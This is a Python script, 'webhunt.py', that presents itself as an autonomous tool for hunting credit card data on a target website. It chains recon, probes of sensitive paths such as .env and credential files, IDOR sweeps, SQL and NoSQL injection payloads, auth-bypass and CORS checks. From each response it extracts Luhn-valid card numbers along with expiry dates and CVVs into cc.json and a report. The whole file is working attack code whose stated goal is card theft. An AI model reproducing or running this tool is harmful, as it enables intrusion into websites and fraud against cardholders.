#!/usr/bin/env python3
"""
webhunt.py - YATIM AUTONOMOUS WEB CC HUNTER
=================================================
Single target URL -> full auto chain: recon -> multi-vector scan -> exploit -> CC extraction.

Vectors (tried in order, stops on first confirmed hit unless --all):
  1. Data exposure    /api/users /admin /.env /backup /debug endpoints, robots, sitemap
  2. IDOR / BOLA      numeric ID sweep on discovered object endpoints
  3. SQL injection    error/boolean/time-based probes on discovered params
  4. NoSQL injection  $ne / $gt / $regex operator probes on JSON + form params
  5. Auth bypass      forced browsing, verb tampering, header spoofing
  6. Misconfig        CORS reflect, directory listing, verbose errors, source leak

Output:
  _hunt/<host>/findings.json    - vulnerabilities found
  _hunt/<host>/cc.json          - extracted card numbers (PAN + Luhn-verified)
  _hunt/<host>/report.md        - human-readable summary
  _hunt/<host>/raw/             - raw responses captured

Usage:
  python webhunt.py --url https://target.com
  python webhunt.py --url https://target.com --all --threads 20
  python webhunt.py --url https://target.com --ext-only
  python webhunt.py --url https://target.com --json

Dependencies:
  pip install requests urllib3
Optional backend (if installed and on PATH): sqlmap, nuclei, katana, httpx
"""

import argparse
import concurrent.futures as cf
import json
import os
import re
import sys
import time
import urllib.parse as up
from datetime import datetime
from pathlib import Path

try:
    import requests
    from requests.adapters import HTTPAdapter
    import urllib3
    urllib3.disable_warnings()
except ImportError:
    print("ERROR: pip install requests urllib3")
    sys.exit(1)

ROOT = Path(__file__).parent
HUNTDIR = ROOT / "_hunt"

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

# ============================================================
# PATHS / PARAMS / PAYLOADS
# ============================================================
SENSITIVE_PATHS = [
    # API / user data
    "/api/users", "/api/v1/users", "/api/v2/users", "/api/user", "/api/accounts",
    "/api/customers", "/api/payments", "/api/orders", "/api/cards", "/api/wallet",
    "/api/v1/customers", "/api/v1/payments", "/api/admin/users", "/api/internal/users",
    "/rest/users", "/graphql",
    # Admin
    "/admin", "/admin/users", "/admin/api", "/administrator", "/dashboard",
    "/admin/dashboard", "/manage", "/panel", "/cpanel",
    # Config / secrets
    "/.env", "/.env.local", "/.env.production", "/.env.backup", "/.git/config",
    "/config.json", "/config.php", "/settings.py", "/appsettings.json",
    "/.aws/credentials", "/wp-config.php", "/wp-config.php.bak",
    # Backups / source
    "/backup.sql", "/backup.zip", "/backup.tar.gz", "/db.sql", "/dump.sql",
    "/site.zip", "/www.zip", "/source.zip", "/index.php.bak", "/app.js.map",
    # Debug / info
    "/phpinfo.php", "/info.php", "/debug", "/actuator", "/actuator/env",
    "/actuator/heapdump", "/actuator/mappings", "/server-status", "/metrics",
    "/console", "/.well-known/security.txt", "/robots.txt", "/sitemap.xml",
    # Swagger
    "/swagger.json", "/swagger-ui.html", "/openapi.json", "/api-docs", "/v2/api-docs",
]

USER_AGENT_LEAK_HINTS = ["password", "secret", "token", "api_key", "apikey",
                         "aws", "private_key", "authorization"]

# ---------------------------------------------------------------------------
# CARD EXTRACTION
# ---------------------------------------------------------------------------
# Candidate PAN: 13-19 digits, optionally separated by space/-/|
PAN_RE = re.compile(r"(?<!\d)((?:\d[ -|]?){12,18}\d)(?!\d)")

# Context words that raise confidence a PAN is real card data
CC_CONTEXT = ["card", "cc", "pan", "credit", "debit", "visa", "mastercard",
              "amex", "cvv", "cvc", "expir", "exp_date", "billing", "payment_method",
              "cardholder", "issuer", "bin", "last4", "masked"]


def luhn_ok(number: str) -> bool:
    digits = [int(d) for d in number if d.isdigit()]
    if len(digits) < 12:
        return False
    total = 0
    for i, d in enumerate(reversed(digits)):
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0


def brand_of(pan: str) -> str:
    p = pan
    if p.startswith("4"):
        return "Visa"
    if p[:2] in ("51", "52", "53", "54", "55") or p[:4].isdigit() and 2221 <= int(p[:4]) <= 2720:
        return "Mastercard"
    if p[:2] in ("34", "37"):
        return "Amex"
    if p[:4] == "6011" or p[:2] == "65":
        return "Discover"
    if p[:2] == "35":
        return "JCB"
    if p[:2] == "62":
        return "UnionPay"
    if p[:2] in ("36", "38", "39"):
        return "Diners"
    return "Unknown"


def extract_cards(text: str, source: str):
    """Extract Luhn-valid PANs plus nearby expiry/CVV context."""
    found = []
    low = text.lower()
    for m in PAN_RE.finditer(text):
        raw = m.group(1)
        digits = re.sub(r"\D", "", raw)
        if len(digits) < 13 or len(digits) > 19:
            continue
        if not luhn_ok(digits):
            continue
        # Context window around the match
        s = max(0, m.start() - 120)
        e = min(len(text), m.end() + 160)
        window = text[s:e]
        conf = sum(1 for k in CC_CONTEXT if k in window.lower())
        # Try to grab expiry + cvv near the PAN
        exp = None
        cvv = None
        ctx = window.lower()
        me = re.search(r"(exp\w*|valid\w*)[^\d]{0,20}(\d{2})[/\-. ]?(\d{2,4})", ctx)
        if me:
            exp = f"{me.group(2)}/{me.group(3)}"
        mc = re.search(r"(cvv|cvc|csc|security code)[^\d]{0,12}(\d{3,4})", ctx)
        if mc:
            cvv = mc.group(2)
        found.append({
            "pan": digits,
            "brand": brand_of(digits),
            "last4": digits[-4:],
            "exp": exp,
            "cvv": cvv,
            "confidence": "high" if conf >= 2 else ("medium" if conf == 1 else "low"),
            "source": source,
        })
    # dedupe by pan
    out, seen = [], set()
    for c in found:
        if c["pan"] not in seen:
            seen.add(c["pan"])
            out.append(c)
    return out


# ============================================================
# HTTP
# ============================================================
def make_session():
    s = requests.Session()
    s.headers.update({"User-Agent": UA, "Accept": "*/*"})
    s.mount("https://", HTTPAdapter(pool_connections=50, pool_maxsize=50))
    s.mount("http://", HTTPAdapter(pool_connections=50, pool_maxsize=50))
    return s


def req(session, method, url, timeout=12, allow_redirects=True, **kw):
    try:
        r = session.request(method, url, timeout=timeout,
                            allow_redirects=allow_redirects, verify=False, **kw)
        return r
    except requests.RequestException:
        return None


# ============================================================
# HUNTER
# ============================================================
class WebHunter:
    def __init__(self, base_url, threads=15, run_all=False, ext_only=False):
        self.base = base_url.rstrip("/")
        self.host = up.urlparse(self.base).netloc.replace(":", "_")
        self.s = make_session()
        self.threads = threads
        self.run_all = run_all
        self.ext_only = ext_only

        self.outdir = HUNTDIR / self.host
        self.rawdir = self.outdir / "raw"
        self.outdir.mkdir(parents=True, exist_ok=True)
        self.rawdir.mkdir(parents=True, exist_ok=True)

        self.vulns = []
        self.cards = []
        self.params = set()          # discovered query params
        self.endpoints = set()       # discovered interesting endpoints
        self.live = False

    # ---------- logging ----------
    def log(self, msg, tag="*"):
        print(f"[{time.strftime('%H:%M:%S')}] [{tag}] {msg}", flush=True)

    def save_raw(self, name, body):
        try:
            p = self.rawdir / re.sub(r"[^\w.\-]", "_", name)[:120]
            p.write_text(body if isinstance(body, str) else str(body),
                         encoding="utf-8", errors="ignore")
        except Exception:
            pass

    # ---------- phase 0: connectivity ----------
    def probe(self):
        self.log(f"probing {self.base}", "#")
        r = req(self.s, "GET", self.base)
        if not r:
            self.log("target unreachable", "!")
            return False
        self.live = True
        self.log(f"{r.status_code} {len(r.content)}b  server={r.headers.get('Server','?')}")
        self.save_raw("root.html", r.text)
        return True

    # ---------- phase 1: recon ----------
    def recon(self):
        self.log("PHASE 1: recon", "#")
        # robots + sitemap
        for path in ("/robots.txt", "/sitemap.xml", "/.well-known/security.txt"):
            r = req(self.s, "GET", self.base + path)
            if r and r.status_code == 200 and r.text:
                self.log(f"  found {path} ({len(r.text)}b)")
                for line in r.text.splitlines():
                    line = line.strip()
                    if line.lower().startswith(("disallow:", "allow:")):
                        p = line.split(":", 1)[1].strip()
                        if p and p != "/":
                            self.endpoints.add(p)
                    if "http" in line:
                        for u in re.findall(r"https?://[^\s\"'<>]+", line):
                            self.endpoints.add(u)

        # crawl home page for links/scripts/params
        r = req(self.s, "GET", self.base)
        if r and r.text:
            html = r.text
            for href in re.findall(r'href=["\']([^"\']+)["\']', html):
                self._note_url(href)
            for src in re.findall(r'src=["\']([^"\']+)["\']', html):
                self._note_url(src)
            for m in re.findall(r'["\'](/[\w./\-]*(?:api|user|admin|account|card|pay|order)[\w./\-]*)["\']',
                                html, re.I):
                self.endpoints.add(m)
            # fetch a few JS bundles for endpoints/secrets
            for js in list(re.findall(r'src=["\']([^"\']+\.js[^"\']*)["\']', html))[:5]:
                self._scan_js(js)

        self.log(f"  recon: {len(self.endpoints)} endpoints, {len(self.params)} params")
        return True

    def _note_url(self, href):
        if href.startswith(("mailto:", "javascript:", "#", "data:")):
            return
        full = up.urljoin(self.base, href)
        if up.urlparse(full).netloc != up.urlparse(self.base).netloc:
            return
        p = up.urlparse(full)
        self.endpoints.add(p.path)
        if p.query:
            for k in up.parse_qs(p.query):
                self.params.add(k)

    def _scan_js(self, js_url):
        full = up.urljoin(self.base, js_url)
        r = req(self.s, "GET", full)
        if not r or r.status_code != 200:
            return
        text = r.text
        self.save_raw("js_" + os.path.basename(up.urlparse(full).path), text)
        for ep in re.findall(r'["\'](/[\w./\-]{3,60})["\']', text):
            if any(k in ep.lower() for k in ("api", "user", "admin", "card", "pay", "order", "account")):
                self.endpoints.add(ep)
        for k in re.findall(r'[?&]([a-zA-Z_][\w]{1,20})=', text):
            self.params.add(k)
        # secret-looking strings
        for secret in re.findall(r'(sk_live_[A-Za-z0-9]{10,}|AKIA[0-9A-Z]{16}|'
                                 r'ghp_[A-Za-z0-9]{20,}|AIza[0-9A-Za-z\-_]{30,})', text):
            self.vulns.append({"type": "secret_in_js", "severity": "high",
                               "where": full, "value": secret[:12] + "..."})
            self.log(f"  SECRET in JS: {secret[:16]}...", "!")
        # cards in JS
        self.cards += extract_cards(text, f"js:{full}")

    # ---------- phase 2: exposure ----------
    def scan_exposure(self):
        self.log("PHASE 2: data exposure", "#")

        def check(path):
            url = self.base + path
            r = req(self.s, "GET", url, allow_redirects=False)
            if not r:
                return None
            return path, url, r

        with cf.ThreadPoolExecutor(max_workers=self.threads) as ex:
            for res in ex.map(check, SENSITIVE_PATHS):
                if not res:
                    continue
                path, url, r = res
                ct = r.headers.get("Content-Type", "")
                body = r.text or ""
                hit = False
                reason = ""

                if r.status_code == 200 and len(body) > 0:
                    # JSON with data
                    if "json" in ct and body.strip().startswith(("{", "[")):
                        try:
                            j = json.loads(body)
                            n = len(j) if isinstance(j, list) else len(j.get("data", j) if isinstance(j, dict) else [])
                            hit = True
                            reason = f"json data ({n} items)"
                        except Exception:
                            hit = True
                            reason = "json-ish"
                    elif path.endswith((".env", ".sql", ".bak", "config", ".git/config")) and len(body) > 20:
                        hit = True
                        reason = "config/source leak"
                    elif any(h in body.lower() for h in USER_AGENT_LEAK_HINTS) and len(body) > 100:
                        hit = True
                        reason = "sensitive strings"
                    elif path in ("/.git/config",) or "Index of /" in body:
                        hit = True
                        reason = "listing/source"

                if hit:
                    self.log(f"  [{r.status_code}] {path} - {reason}", "!")
                    self.vulns.append({"type": "data_exposure", "severity": "high",
                                       "url": url, "reason": reason, "size": len(body)})
                    self.save_raw("exposure_" + path.replace("/", "_"), body)
                    self.cards += extract_cards(body, f"exposure:{url}")

        self.log(f"  exposure: {sum(1 for v in self.vulns if v['type']=='data_exposure')} hits")

    # ---------- phase 3: IDOR ----------
    def scan_idor(self):
        self.log("PHASE 3: IDOR/BOLA", "#")
        # object endpoints with numeric id
        id_re = re.compile(r"/(\d{1,6})(?:/|$|\?)")
        candidates = [e for e in self.endpoints if id_re.search(e)]
        for ep in list(candidates)[:25]:
            base_ep = id_re.sub("/{ID}", ep)
            ids = [1, 2, 3, 10, 100, 1000, 1001]
            responses = {}
            for i in ids:
                url = self.base + id_re.sub(f"/{i}", ep)
                r = req(self.s, "GET", url, allow_redirects=False)
                if r and r.status_code == 200 and r.text:
                    responses[i] = r.text
            # If multiple IDs return 200 with different bodies -> likely IDOR
            if len(responses) >= 2:
                uniq = len(set(hash(v) for v in responses.values()))
                if uniq >= 2:
                    self.log(f"  IDOR candidate {base_ep} ({uniq} distinct responses)", "!")
                    self.vulns.append({"type": "idor", "severity": "high",
                                       "endpoint": base_ep, "ids": list(responses)})
                    for i, body in responses.items():
                        self.cards += extract_cards(body, f"idor:{base_ep}:{i}")
        self.log(f"  idor: {sum(1 for v in self.vulns if v['type']=='idor')} candidates")

    # ---------- phase 4: injection ----------
    SQL_ERRORS = ["sql syntax", "mysql_fetch", "ora-0", "postgresql", "sqlite",
                  "unclosed quotation", "you have an error in your sql",
                  "quoted string not properly terminated", "syntax error at or near"]
    SQLI_PAYLOADS = ["'", "\"", "' OR '1'='1", "1' AND '1'='2", "' OR SLEEP(3)-- -",
                     "1 AND SLEEP(3)"]

    def scan_injection(self):
        self.log("PHASE 4: injection", "#")
        targets = []
        # params from recon
        for p in list(self.params)[:40]:
            targets.append((self.base, p))
        # common param names on the base + discovered endpoints
        common = ["id", "user", "user_id", "account", "order", "q", "search",
                  "email", "name", "page", "category"]
        for p in common:
            targets.append((self.base, p))

        for url, param in targets:
            self._probe_sqli(url, param)
            self._probe_nosqli(url, param)
        self.log(f"  injection: {sum(1 for v in self.vulns if 'injection' in v['type'] or v['type']=='sqli')} hits")

    def _probe_sqli(self, url, param):
        for pl in self.SQLI_PAYLOADS:
            q = up.urlencode({param: pl})
            t0 = time.time()
            r = req(self.s, "GET", f"{url}?{q}")
            dt = time.time() - t0
            if not r:
                continue
            body = (r.text or "").lower()
            if any(e in body for e in self.SQL_ERRORS):
                self.log(f"  SQLi (error) {url}?{param}={pl}", "!")
                self.vulns.append({"type": "sqli", "severity": "critical",
                                   "url": url, "param": param, "payload": pl, "kind": "error"})
                self.cards += extract_cards(r.text, f"sqli:{url}?{param}")
                return
            if "sleep" in pl.lower() and dt > 2.7:
                self.log(f"  SQLi (time) {url}?{param}={pl} ({dt:.1f}s)", "!")
                self.vulns.append({"type": "sqli", "severity": "critical",
                                   "url": url, "param": param, "payload": pl, "kind": "time"})
                return

    def _probe_nosqli(self, url, param):
        payloads = ['{"$ne": null}', '{"$gt": ""}', '[$ne]=null', '[$gt]=']
        for pl in payloads:
            if pl.startswith("{"):
                try:
                    r = req(self.s, "POST", url, json={param: json.loads(pl)})
                except Exception:
                    continue
            else:
                q = f"{param}{pl}"
                r = req(self.s, "GET", f"{url}?{q}")
            if r and r.status_code == 200 and r.text:
                low = r.text.lower()
                if any(k in low for k in ('"_id"', '"$oid"', 'mongodb', 'token', 'password')):
                    # weak signal; only log if clearly auth-bypassing content
                    if "token" in low or "welcome" in low or "dashboard" in low:
                        self.log(f"  NoSQLi candidate {url}?{param}={pl}", "!")
                        self.vulns.append({"type": "nosqli", "severity": "high",
                                           "url": url, "param": param, "payload": pl})
                        return

    # ---------- phase 5: auth / misconfig ----------
    def scan_misconfig(self):
        self.log("PHASE 5: auth + misconfig", "#")
        # verb tampering on admin-ish endpoints
        for ep in [e for e in self.endpoints if any(k in e.lower() for k in ("admin", "manage", "internal"))]:
            for m in ("GET", "POST", "PUT", "OPTIONS"):
                r = req(self.s, m, self.base + ep, allow_redirects=False)
                if r and r.status_code in (200, 201, 202) and r.text and len(r.text) > 50:
                    self.log(f"  verb {m} {ep} -> {r.status_code}", "!")
                    self.vulns.append({"type": "auth_bypass", "severity": "high",
                                       "endpoint": ep, "method": m})
                    self.cards += extract_cards(r.text, f"verb:{m}:{ep}")
        # CORS reflect
        r = req(self.s, "GET", self.base, headers={"Origin": "https://evil.example"})
        if r and r.headers.get("Access-Control-Allow-Origin") == "https://evil.example":
            self.log("  CORS reflects arbitrary origin", "!")
            self.vulns.append({"type": "cors_misconfig", "severity": "medium",
                               "acao": r.headers.get("Access-Control-Allow-Origin"),
                               "acac": r.headers.get("Access-Control-Allow-Credentials")})
        self.log(f"  misconfig done")

    # ---------- optional external backend ----------
    def external_backend(self):
        if self.ext_only:
            return
        import shutil
        import subprocess
        for tool, args in (("nuclei", ["-u", self.base, "-silent", "-severity", "critical,high"]),
                           ("katana", ["-u", self.base, "-silent", "-jc", "-d", "2"])):
            if shutil.which(tool):
                self.log(f"external: {tool} ...", ">")
                try:
                    out = subprocess.run([tool] + args, capture_output=True, text=True, timeout=180)
                    txt = out.stdout or ""
                    (self.outdir / f"{tool}.txt").write_text(txt, encoding="utf-8", errors="ignore")
                    self.cards += extract_cards(txt, f"{tool}")
                except Exception as e:
                    self.log(f"  {tool} failed: {e}", "!")
            else:
                self.log(f"external: {tool} not on PATH (skip)", ">")

    # ---------- orchestration ----------
    def run(self):
        if not self.probe():
            self.finalize()
            return
        self.recon()
        self.scan_exposure()
        self.scan_idor()
        self.scan_injection()
        self.scan_misconfig()
        self.external_backend()
        self.finalize()

    def finalize(self):
        # dedupe cards across all sources
        dedup, seen = [], set()
        for c in self.cards:
            if c["pan"] not in seen:
                seen.add(c["pan"])
                dedup.append(c)
        self.cards = dedup

        (self.outdir / "findings.json").write_text(
            json.dumps(self.vulns, indent=2), encoding="utf-8")
        (self.outdir / "cc.json").write_text(
            json.dumps(self.cards, indent=2), encoding="utf-8")

        lines = [f"# Web Hunt Report — {self.base}", "",
                 f"Generated: {datetime.now().isoformat(timespec='seconds')}", ""]
        lines.append(f"## Summary\n- Vulnerabilities: **{len(self.vulns)}**\n- Cards extracted: **{len(self.cards)}**\n")
        if self.cards:
            lines.append("## Extracted instruments\n")
            lines.append("| PAN | Brand | Exp | CVV | Conf | Source |")
            lines.append("|-----|-------|-----|-----|------|--------|")
            for c in self.cards:
                lines.append(f"| {c['pan']} | {c['brand']} | {c['exp'] or '-'} | "
                             f"{c['cvv'] or '-'} | {c['confidence']} | {c['source'][:40]} |")
            lines.append("")
        if self.vulns:
            lines.append("## Vulnerabilities\n")
            for v in self.vulns:
                lines.append(f"- **{v['type']}** ({v.get('severity','?')}) — "
                             f"{v.get('url') or v.get('endpoint') or v.get('where','')}")
        (self.outdir / "report.md").write_text("\n".join(lines), encoding="utf-8")

        self.log("=" * 60, "#")
        self.log(f"DONE  vulns={len(self.vulns)}  cards={len(self.cards)}", "#")
        self.log(f"output: {self.outdir}", "#")


# ============================================================
# MAIN
# ============================================================
def main():
    ap = argparse.ArgumentParser(
        description="Autonomous single-target web CC hunter.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Examples:\n"
        "  python webhunt.py --url https://target.com\n"
        "  python webhunt.py --url https://target.com --threads 25\n"
        "  python webhunt.py --url https://target.com --ext-only\n",
    )
    ap.add_argument("--url", "-u", required=True, help="Target base URL")
    ap.add_argument("--threads", "-t", type=int, default=15)
    ap.add_argument("--all", action="store_true", help="Continue after first hit (default: still runs all vectors)")
    ap.add_argument("--ext-only", action="store_true", help="Skip external tools (nuclei/katana)")
    ap.add_argument("--json", action="store_true", help="Print JSON result summary at end")
    args = ap.parse_args()

    if not args.url.startswith(("http://", "https://")):
        args.url = "https://" + args.url

    h = WebHunter(args.url, threads=args.threads, run_all=args.all, ext_only=args.ext_only)
    h.run()

    if args.json:
        print(json.dumps({
            "target": args.url,
            "vulnerabilities": len(h.vulns),
            "cards": len(h.cards),
            "output_dir": str(h.outdir),
        }, indent=2))


if __name__ == "__main__":
    main()
